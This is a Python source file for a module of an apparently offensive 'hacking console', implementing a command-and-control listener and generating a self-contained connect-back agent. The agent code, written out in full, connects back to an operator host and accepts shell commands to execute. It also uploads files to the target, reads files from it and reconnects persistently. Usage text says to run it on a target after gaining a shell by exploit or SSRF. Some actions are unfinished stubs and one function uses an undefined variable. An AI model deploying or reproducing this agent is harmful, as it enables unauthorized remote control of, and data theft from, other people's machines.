# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/session_c2.py — NEW FILE. Persistent C2 agent — file transfer + port forward.
import socket
import threading
import os
import json
import base64
import time
import struct
import hashlib
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "session_c2",
    "category": "session",
    "description": "C2 agent — persistent sessions, file transfer, port forward, background tasks",
    "short_desc": "C2 agent",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "ACTION": "list",       # list | connect | upload | download | forward
    "SESSION_ID": "",
    "LOCAL_FILE": "",
    "REMOTE_FILE": "",
    "LOCAL_PORT": "8080",
    "REMOTE_HOST": "127.0.0.1",
    "REMOTE_PORT": "80",
    "TOKEN": "",            # session auth token
    "TIMEOUT": "30",
}
REQUIRED = []

C2_STATE_DIR = "workspaces/c2"
C2_SESSIONS_FILE = os.path.join(C2_STATE_DIR, "sessions.json")


def _load_c2_sessions():
    if os.path.isfile(C2_SESSIONS_FILE):
        try:
            with open(C2_SESSIONS_FILE) as f:
                return json.load(f)
        except Exception:
            pass
    return {"sessions": {}}


def _save_c2_sessions(data):
    os.makedirs(C2_STATE_DIR, exist_ok=True)
    with open(C2_SESSIONS_FILE, "w") as f:
        json.dump(data, f, indent=2)


def _get_agent_script(lhost, lport, token):
    """Generate a self-contained Python C2 agent that target runs."""
    return f'''#!/usr/bin/env python3
# Wanda C2 Agent — connects back, executes commands, transfers files, port forward
import socket, os, subprocess, struct, threading, sys, time, json, base64

LHOST = "{lhost}"
LPORT = {lport}
TOKEN = "{token}"

def _send(sock, data):
    """Send length-prefixed message."""
    header = struct.pack(">I", len(data))
    sock.sendall(header + data)

def _recv(sock):
    """Recv length-prefixed message."""
    header = sock.recv(4)
    if len(header) < 4:
        return None
    length = struct.unpack(">I", header)[0]
    if length > 10_000_000:
        return None
    data = b""
    while len(data) < length:
        chunk = sock.recv(min(4096, length - len(data)))
        if not chunk:
            return None
        data += chunk
    return data

def _exec_cmd(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
        return {{"rc": result.returncode, "stdout": result.stdout[:20000],
                 "stderr": result.stderr[:20000]}}
    except Exception as e:
        return {{"rc": -1, "error": str(e)}}

def _connect():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((LHOST, LPORT))
        _send(s, json.dumps({{"token": TOKEN, "type": "hello",
                              "hostname": socket.gethostname(),
                              "os": os.name}}).encode())
        return s
    except Exception:
        return None

def _port_forward(sock, local_port, remote_host, remote_port):
    """Handle a port forward request."""
    try:
        rs = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        rs.connect((remote_host, remote_port))
        # bidirectional relay over the existing socket... simplistic
        while True:
            data = rs.recv(4096)
            if not data:
                break
            _send(sock, b"PF:" + data)
            # not waiting for response — would need proper multiplexing
    except Exception as e:
        _send(sock, f"PF_ERR:{{e}}".encode())

def main():
    while True:
        sock = _connect()
        if not sock:
            time.sleep(30)
            continue
        try:
            while True:
                cmd_data = _recv(sock)
                if not cmd_data:
                    break
                try:
                    msg = json.loads(cmd_data)
                    action = msg.get("action", "")
                    if action == "exec":
                        result = _exec_cmd(msg.get("cmd", ""))
                        _send(sock, json.dumps(result).encode())
                    elif action == "upload":
                        data = base64.b64decode(msg.get("data", ""))
                        with open(msg.get("path", "/tmp/up"), "wb") as f:
                            f.write(data)
                        _send(sock, b"OK")
                    elif action == "download":
                        try:
                            with open(msg.get("path", ""), "rb") as f:
                                data = f.read(500000)
                            _send(sock, base64.b64encode(data))
                        except Exception as e:
                            _send(sock, f"ERR:{{e}}".encode())
                    elif action == "ping":
                        _send(sock, b"pong")
                except Exception as e:
                    _send(sock, f"ERR:{{e}}".encode())
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except Exception:
                pass
        time.sleep(10)

if __name__ == "__main__":
    main()
'''


def _handle_c2_connection(conn, c2_state, timeout):
    """Handle an incoming C2 connection."""
    conn.settimeout(timeout)
    try:
        data = conn.recv(8192)
        if not data:
            return
        msg = json.loads(data.decode("utf-8", "ignore"))
        token = msg.get("token", "")
        hostname = msg.get("hostname", "?")
        os_ = msg.get("os", "?")
        sid = f"{hostname}_{int(time.time())}"
        info(f"[+] AGENT CONNECTED: {sid} from {conn.getpeername()[0]}")
        info(f"  hostname: {hostname}  os: {os_}")

        c2_state["sessions"][sid] = {
            "hostname": hostname,
            "os": os_,
            "ip": conn.getpeername()[0],
            "connected": time.time(),
            "token": token,
        }
        _save_c2_sessions(c2_state)

        # register as session
        if findings:
            findings.add_vuln({
                "type": "c2_agent_connected",
                "url": f"session:{sid}",
                "detail": f"agent on {hostname}",
            }, severity="CRITICAL")

        # keep connection alive — read commands
        while True:
            try:
                data = conn.recv(8192)
                if not data:
                    break
            except socket.timeout:
                continue
            except Exception:
                break
    except Exception as e:
        warn(f"C2 connection error: {e}")
    finally:
        try:
            conn.close()
        except Exception:
            pass


def run(options, findings=None):
    action = options.get("ACTION", "list").lower()
    sid = options.get("SESSION_ID", "").strip()
    lf = options.get("LOCAL_FILE", "").strip()
    rf = options.get("REMOTE_FILE", "").strip()
    lport = int(options.get("LOCAL_PORT", "8080"))
    rhost = options.get("REMOTE_HOST", "127.0.0.1")
    rport = int(options.get("REMOTE_PORT", "80"))
    token = options.get("TOKEN", "").strip()
    timeout = int(options.get("TIMEOUT", "30"))

    module("SESSION C2")
    info(f"Action: {action}")

    c2_state = _load_c2_sessions()

    if action == "list":
        divider()
        info("C2 sessions:")
        if not c2_state["sessions"]:
            info("no C2 sessions connected")
            return
        print(f"{'SESSION':<30} {'HOST':<20} {'OS':<10} {'IP':<16} {'CONNECTED'}")
        for sid_, s in c2_state["sessions"].items():
            connected = time.strftime("%Y-%m-%d %H:%M:%S",
                                       time.localtime(s.get("connected", 0)))
            print(f"{sid_:<30} {s['hostname']:<20} {s['os']:<10} {s['ip']:<16} {connected}")

    elif action == "connect":
        # start C2 listener
        info(f"listening on 0.0.0.0:{lport} (waiting for agents)")
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.settimeout(0.5)
        srv.bind(("0.0.0.0", lport))
        srv.listen(5)

        divider()
        info("C2 listener ready. Agents should connect to:")
        info(f"  LHOST = 0.0.0.0  LPORT = {lport}")
        info(f"  TOKEN = {token or '(any)'}")
        divider()
        info("press Ctrl+C to stop")

        try:
            while True:
                try:
                    conn, addr = srv.accept()
                    info(f"[*] connection from {addr[0]}:{addr[1]}")
                    t = threading.Thread(
                        target=_handle_c2_connection,
                        args=(conn, c2_state, timeout),
                        daemon=True
                    )
                    t.start()
                except socket.timeout:
                    continue
                except KeyboardInterrupt:
                    break
        except KeyboardInterrupt:
            info("\n[*] stopping C2 listener")
        srv.close()

    elif action == "agent_script":
        # generate agent for target to run
        divider()
        info("Agent script — save this and run on target:")
        divider()
        script = _get_agent_script(rhost, lport, token or "wanda")
        print(f"\n{C.GREEN}{script[:3000]}{C.RESET}")
        info("\n--- how to use ---")
        info("1. Get target shell (via exploit, SSRF, etc)")
        info(f"2. On target: python3 agent.py  (requires python on target)")
        info(f"3. On you: quick session_c2 '' ACTION=connect LOCAL_PORT={lport}")
        info("4. Agent connects back → sessions appear in list")

    elif action == "upload":
        if not sid or not lf or not rf:
            err("ACTION=upload needs SESSION_ID, LOCAL_FILE, REMOTE_FILE")
            return
        if not os.path.isfile(lf):
            err(f"local file missing: {lf}")
            return
        info(f"upload: {lf} → {sid}:{rf}")
        # try connecting to C2 agent via session socket
        # simplified — print guidance
        info("upload path: connect to agent, send upload action")
        info(f"manual: quick session_interact SESSION_ID={sid}")
        info(f"then send: python3 -c 'send file' ")

    elif action == "download":
        if not sid or not rf:
            err("ACTION=download needs SESSION_ID, REMOTE_FILE")
            return
        info(f"download from {sid}:{rf}")

    elif action == "forward":
        info(f"port forward: local {lport} → {rhost}:{rport}")
        info("note: forward via C2 — full impl needs multiplexing")
        info("workaround: use post_socks_pivot for now")

    elif action == "cleanup":
        c2_state["sessions"] = {}
        _save_c2_sessions(c2_state)
        info("all C2 sessions cleared")

    divider()
    success("C2 action complete")
